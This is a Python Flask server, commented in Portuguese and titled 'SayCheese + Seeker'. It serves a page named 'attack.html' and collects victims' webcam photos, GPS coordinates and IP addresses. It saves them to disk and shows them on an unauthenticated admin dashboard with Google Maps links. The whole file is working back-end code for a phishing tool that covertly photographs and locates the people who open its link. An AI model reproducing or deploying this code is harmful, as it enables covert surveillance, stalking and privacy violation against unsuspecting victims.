# server_completo.py - SayCheese + Seeker
from flask import Flask, request, render_template, jsonify, send_from_directory
import os
import base64
import json
from datetime import datetime

app = Flask(__name__)

# Pastas
PHOTO_FOLDER = 'data/photos'
os.makedirs(PHOTO_FOLDER, exist_ok=True)
DATA_FILE = 'data/locations.json'

@app.route('/')
def index():
    return render_template('attack.html')

@app.route('/upload_photo', methods=['POST'])
def upload_photo():
    try:
        data = request.get_json()
        image_data = data.get('image', '')
        
        if 'base64,' in image_data:
            image_data = image_data.split('base64,')[1]
        elif ',' in image_data:
            image_data = image_data.split(',')[1]
        
        filename = f"photo_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
        filepath = os.path.join(PHOTO_FOLDER, filename)
        
        with open(filepath, 'wb') as f:
            f.write(base64.b64decode(image_data))
        
        print(f"Foto: {filename} - IP: {request.remote_addr}")
        return jsonify({'status': 'ok'}), 200
    except Exception as e:
        print(f"ERRO: {e}")
        return jsonify({'status': 'error'}), 200

@app.route('/upload_location', methods=['POST'])
def upload_location():
    try:
        data = request.get_json()
        
        location_data = {
            'timestamp': datetime.now().isoformat(),
            'ip': request.remote_addr,
            'lat': data.get('lat'),
            'lon': data.get('lon'),
            'accuracy': data.get('accuracy'),
            'maps_link': f"https://www.google.com/maps?q={data.get('lat')},{data.get('lon')}"
        }
        
        if os.path.exists(DATA_FILE):
            with open(DATA_FILE, 'r') as f:
                locations = json.load(f)
        else:
            locations = []
        
        locations.append(location_data)
        
        with open(DATA_FILE, 'w') as f:
            json.dump(locations, f, indent=2)
        
        print(f"Local: {data.get('lat')}, {data.get('lon')} - IP: {request.remote_addr}")
        return jsonify({'status': 'ok'}), 200
    except Exception as e:
        print(f"ERRO: {e}")
        return jsonify({'status': 'error'}), 200

@app.route('/log_ip', methods=['POST'])
def log_ip():
    try:
        data = request.get_json()
        print(f"IP: {data.get('ip')}")
        return jsonify({'status': 'ok'}), 200
    except:
        return jsonify({'status': 'ok'}), 200

@app.route('/admin')
def admin():
    locations = []
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, 'r') as f:
            locations = json.load(f)
    
    photos = []
    if os.path.exists(PHOTO_FOLDER):
        photos = os.listdir(PHOTO_FOLDER)
        photos.sort(reverse=True)
    
    html = '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>SaySeek Admin</title>
        <meta charset="UTF-8">
        <style>
            body { font-family: Arial; background: #1a1a2e; color: white; padding: 20px; }
            h1 { color: #00ff88; }
            .card { background: #16213e; padding: 15px; margin: 10px 0; border-radius: 10px; }
            img { max-width: 200px; margin: 5px; border-radius: 5px; }
            .stats { display: flex; gap: 20px; margin: 20px 0; }
            .stat { background: #0f3460; padding: 15px; border-radius: 10px; text-align: center; }
            .num { font-size: 30px; font-weight: bold; color: #00ff88; }
            a { color: #00ff88; }
        </style>
    </head>
    <body>
        <h1>SaySeek Admin</h1>
        <div class="stats">
            <div class="stat"><div class="num">''' + str(len(locations)) + '''</div><div>Localizacoes</div></div>
            <div class="stat"><div class="num">''' + str(len(photos)) + '''</div><div>Fotos</div></div>
        </div>
        <h2>Localizacoes</h2>
    '''
    for loc in reversed(locations[-20:]):
        html += f'''
        <div class="card">
            <p>IP: {loc.get('ip', 'N/A')}</p>
            <p>Lat/Lon: {loc.get('lat', 'N/A')}, {loc.get('lon', 'N/A')}</p>
            <p>Precisao: {loc.get('accuracy', 'N/A')}m</p>
            <a href="{loc.get('maps_link', '#')}" target="_blank">Abrir no Google Maps</a>
        </div>
        '''
    html += '<h2>Fotos</h2><div class="card">'
    for photo in photos[-20:]:
        html += f'<img src="/photos/{photo}" />'
    html += '</div></body></html>'
    return html

@app.route('/photos/<filename>')
def serve_photo(filename):
    return send_from_directory(PHOTO_FOLDER, filename)

if __name__ == '__main__':
    print("Servidor rodando em http://localhost:5000")
    app.run(host='0.0.0.0', port=5000, debug=True)